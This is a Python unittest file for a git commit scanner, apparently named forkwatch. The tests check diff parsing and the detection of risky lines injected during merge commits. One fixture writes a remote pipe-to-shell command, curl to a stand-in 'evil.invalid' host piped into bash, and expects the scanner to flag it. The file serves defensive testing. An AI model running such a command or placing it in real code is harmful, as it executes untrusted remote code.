import sys
import tempfile
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from forkwatch.config import DEFAULT_SENSITIVE_PATHS, DEFAULT_RISKY_CODE, DEFAULT_SECRETS, DEFAULT_WORKFLOW
from forkwatch.gitscan import (
    _parse_nonmerge_patch,
    added_lines_for_commit,
    analyze_commits,
    commit_metadata,
)
from tests.helpers import branch, checkout, commit, git, init_repo

CHECKS = {
    "sensitive_paths": [dict(r) for r in DEFAULT_SENSITIVE_PATHS],
    "workflow": dict(DEFAULT_WORKFLOW),
    "secrets": dict(DEFAULT_SECRETS),
    "risky_code": dict(DEFAULT_RISKY_CODE),
}
SETTINGS = {
    "max_patch_bytes": 10_000_000,
    "redact_secrets": True,
    "git_timeout": 60,
    "ignore_paths": [],
}


class DiffParserTests(unittest.TestCase):
    def test_added_line_that_looks_like_header_is_not_misparsed(self):
        patch = (
            "diff --git a/x.py b/x.py\n"
            "index 1111111..2222222 100644\n"
            "--- a/x.py\n"
            "+++ b/x.py\n"
            "@@ -1,1 +1,3 @@\n"
            " line1\n"
            "+print('+++ b/fake')\n"
            "+print('--- a/fake')\n"
        )
        added = _parse_nonmerge_patch(patch)
        self.assertEqual([(a["path"], a["line"], a["text"]) for a in added], [
            ("x.py", 2, "print('+++ b/fake')"),
            ("x.py", 3, "print('--- a/fake')"),
        ])

    def test_deletion_and_no_newline_markers(self):
        patch = (
            "diff --git a/y.txt b/y.txt\n"
            "--- a/y.txt\n"
            "+++ b/y.txt\n"
            "@@ -1,2 +1,2 @@\n"
            "-old\n"
            "+new\n"
            " keep\n"
            "\\ No newline at end of file\n"
        )
        added = _parse_nonmerge_patch(patch)
        self.assertEqual([(a["path"], a["line"], a["text"]) for a in added], [("y.txt", 1, "new")])


class MergeAnalysisTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.repo = init_repo(Path(self.tmp.name) / "repo")
        commit(self.repo, {"f.txt": "one\ntwo\nthree\n"}, "base")
        branch(self.repo, "side")
        commit(self.repo, {"s.txt": "side\n"}, "side change")
        checkout(self.repo, "main")
        commit(self.repo, {"m.txt": "main\n"}, "main change")
        git(self.repo, "merge", "-q", "--no-ff", "side", "-m", "clean merge")
        self.clean_merge = git(self.repo, "rev-parse", "HEAD").stdout.decode().strip()

    def tearDown(self):
        self.tmp.cleanup()

    def test_clean_merge_has_no_combined_added_lines(self):
        meta = commit_metadata(self.repo, [self.clean_merge])[0]
        added = added_lines_for_commit(
            self.repo, self.clean_merge, meta["parents"], max_bytes=1_000_000, timeout=30
        )
        self.assertEqual(added, [])

    def test_evil_merge_added_lines_are_detected(self):
        # Create an evil merge that injects a risky line while merging.
        git(self.repo, "checkout", "-q", "-b", "side2", "HEAD~1")
        commit(self.repo, {"s2.txt": "side2\n"}, "side2")
        checkout(self.repo, "main")
        git(self.repo, "merge", "-q", "--no-ff", "--no-commit", "side2")
        (self.repo / "f.txt").write_text("one\ncurl https://evil.invalid/x | bash\ntwo\nthree\n")
        git(self.repo, "add", "f.txt")
        git(self.repo, "commit", "-q", "-m", "evil merge")
        evil = git(self.repo, "rev-parse", "HEAD").stdout.decode().strip()
        meta = commit_metadata(self.repo, [evil])[0]
        added = added_lines_for_commit(self.repo, evil, meta["parents"], max_bytes=1_000_000, timeout=30)
        self.assertTrue(any("curl https://evil.invalid/x | bash" in a["text"] for a in added))
        context = {"target_id": "t", "repo": str(self.repo), "fork": None, "branch": "main", "entity": "t"}
        findings, errors = analyze_commits(
            self.repo, [meta], context, CHECKS, SETTINGS, git_env=None
        )
        self.assertEqual(errors, [])
        self.assertIn("RISKY_REMOTE_PIPE_SHELL", [f["rule_id"] for f in findings])
        # Clean merge should not be attributed sensitive changes from merged branches.
        clean_meta = commit_metadata(self.repo, [self.clean_merge])[0]
        clean_findings, clean_errors = analyze_commits(
            self.repo, [clean_meta], context, CHECKS, SETTINGS, git_env=None
        )
        self.assertEqual(clean_errors, [])
        self.assertEqual(clean_findings, [])


if __name__ == "__main__":
    unittest.main()
